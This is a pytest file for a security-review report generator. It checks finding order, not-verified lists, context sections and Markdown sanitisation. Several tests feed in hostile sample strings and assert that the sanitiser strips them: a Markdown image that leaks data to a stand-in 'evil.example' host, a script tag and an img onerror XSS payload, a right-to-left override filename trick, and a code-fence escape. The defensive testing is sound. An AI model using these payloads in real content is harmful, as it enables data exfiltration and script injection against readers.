import pytest

from securespec.report import build_report, fence_for, render_markdown, safe_text


def run_dict(results, derivation_extra=()):
    reqs = [{"requirement": {"asvs_id": i, "chapter": "Authorization", "section": "Access", "text": f"Verify {i}.",
                             "level": 1, "capability_tags": [], "verifiability": "code"},
             "cls": cls, "reason": "because", "trigger_phrase": "by its ID", "confirmed": conf}
            for i, cls, conf in [("v5.0.0-8.2.1", "Mandatory", True), ("v5.0.0-8.2.2", "Mandatory", True),
                                 ("v5.0.0-8.3.1", "Mandatory", True), ("v5.0.0-8.4.1", "Recommended", False),
                                 ("v5.0.0-9.9.9", "Not applicable", False), *derivation_extra]]
    return {"id": "r1", "status": "done", "mode": "snippet", "description": "An endpoint for invoices",
            "target_level": 1, "assumptions": ["auth is done by the gateway"], "warnings": ["w"],
            "derivation": {"requirements": reqs}, "results": results, "context": {
                "analysed": ["snippet.py"], "not_analysed": [{"path": "x.txt", "reason": "not a Python file"}],
                "files_read": [{"path": "snippet.py", "reason": "changed file"}], "searched": [{}, {}],
                "unresolved": [{"name": "get_user", "file": "snippet.py", "line": 3, "reason": "external", "referenced_by": "f"}],
                "notes": ["n"], "context_truncated": False}}


def res(i, verdict, **kw):
    return {"asvs_id": i, "verdict": verdict, "source": "none", "evidence": [], "missing_context": [],
            "explanation": "", "flags": [], **kw}


def test_findings_are_sorted_violated_first_then_by_severity():
    rep = build_report(run_dict([res("v5.0.0-8.2.1", "Satisfied"), res("v5.0.0-8.2.2", "Violated", severity="Low"),
                                 res("v5.0.0-8.3.1", "Insufficient Evidence")]))
    assert [f.verdict for f in rep.findings] == ["Violated", "Insufficient Evidence", "Satisfied"]
    assert rep.counts == {"Satisfied": 1, "Violated": 1, "Insufficient Evidence": 1, "verified": 3, "not_verified": 2}


def test_unconfirmed_and_not_applicable_requirements_are_listed_as_not_verified():
    rep = build_report(run_dict([res("v5.0.0-8.2.1", "Insufficient Evidence")]))
    nv = {n.asvs_id: n for n in rep.not_verified}
    assert "v5.0.0-8.4.1" in nv and "Not confirmed" in nv["v5.0.0-8.4.1"].reason
    assert "Not applicable" in nv["v5.0.0-9.9.9"].reason


def test_context_section_lists_unread_code_and_skipped_files():
    rep = build_report(run_dict([]))
    assert rep.context.files_not_analysed == ["x.txt: not a Python file"]
    assert "get_user (written in snippet.py:3, used by f): external" in rep.context.unresolved
    md = render_markdown(rep)
    assert "never treated as Satisfied" in md and "could not read" in md and "not a penetration test" in md


@pytest.mark.parametrize("attack,must_not_contain", [
    ("![x](https://evil.example/?q=SECRET)", "!["),
    ("click [here](https://evil.example/steal)", "](https"),
    ("<img src=x onerror=alert(1)>", "<img"),
    ("<script>alert(1)</script>", "<script"),
    ("ping @victim please", "@victim"),
    ("evil ‮txt.exe", "‮"),
    ("nul\x00byte", "\x00"),
])
def test_untrusted_text_cannot_load_images_links_html_or_mentions(attack, must_not_contain):
    assert must_not_contain not in safe_text(attack)


def test_safe_text_truncates_long_text():
    assert len(safe_text("A" * 100_000)) <= 4000


def test_rendered_report_has_no_active_content_even_when_every_field_is_hostile():
    evil = "![x](https://evil.example/?q=1) <script>x</script> [a](https://e.example) @bob"
    rep = build_report(run_dict([res("v5.0.0-8.2.1", "Violated", explanation=evil, suggested_fix=evil,
                                     missing_context=[evil], severity="High", cwe="CWE-639")]))
    md = render_markdown(rep)
    assert "![" not in md and "<script" not in md and "](https" not in md and "@bob" not in md


def test_evidence_cannot_close_its_own_code_fence():
    code = "x = '''\n```\n# now outside the fence: ![x](https://evil.example)\n```'''"
    assert len(fence_for(code)) >= 4
    rep = build_report(run_dict([res("v5.0.0-8.2.1", "Violated",
                                     evidence=[{"file": "snippet.py", "start_line": 1, "end_line": 4, "quoted_code": code}])]))
    md = render_markdown(rep)
    fence = fence_for(code)
    assert md.count(fence + "python") == 1 and md.count("\n" + fence + "\n") >= 1


def test_report_never_contains_more_code_than_the_evidence():
    secret = "SECRET_FILE_CONTENT_THAT_IS_NOT_EVIDENCE"
    run = run_dict([res("v5.0.0-8.2.1", "Satisfied")])
    run["code"] = secret                                   # the API never exposes this, but prove the report ignores it
    assert secret not in render_markdown(build_report(run))


def test_failed_run_shows_the_error():
    run = run_dict([])
    run.update(status="failed", error="the run timed out")
    md = render_markdown(build_report(run))
    assert "The run failed" in md and "timed out" in md
